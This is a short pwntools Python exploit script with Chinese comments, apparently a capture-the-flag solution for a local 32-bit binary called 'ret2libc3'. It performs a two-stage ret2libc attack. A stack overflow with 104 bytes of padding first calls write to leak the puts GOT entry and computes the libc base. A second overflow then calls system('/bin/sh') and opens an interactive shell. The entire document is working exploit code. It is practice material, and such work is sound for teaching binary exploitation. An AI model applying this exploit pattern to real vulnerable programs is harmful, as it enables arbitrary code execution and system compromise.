from pwn import *

context.log_level = 'info'

write_plt = 0x8049070
puts_got  = 0x804c014
main      = 0x80491bd

puts_off   = 0x73290
system_off = 0x48180
binsh_off  = 0x1bd0d5

p = process('./ret2libc3')

# ---- 第一轮：write(1, puts@got, 4) 泄露、然后回 main ----
p.recvuntil(b'leak it yourself')                       # banner 1
payload1 = b'A' * 104 + p32(write_plt) + p32(main) + p32(1) + p32(puts_got) + p32(4)
p.sendline(payload1)

p.recvuntil(b'bye\n')                                  # main 里的 puts("bye")
leak = u32(p.recv(4))                                  # 恰好 4 字节
log.info('puts 真实地址 = %#x', leak)

libc_base = leak - puts_off
log.info('libc 基址 = %#x', libc_base)

system = libc_base + system_off
binsh  = libc_base + binsh_off
log.info('system = %#x, /bin/sh = %#x', system, binsh)

assert libc_base & 0xfff == 0, '基址不是页对齐，泄露有问题'
assert 0xf6000000 < libc_base < 0xfa000000, '基址不在 libc 映射范围'

# ---- 第二轮：system("/bin/sh") ----
p.recvuntil(b'leak it yourself')                       # banner 2
payload2 = b'A' * 104 + p32(system) + p32(0xdeadbeef) + p32(binsh)
p.sendline(payload2)

p.interactive()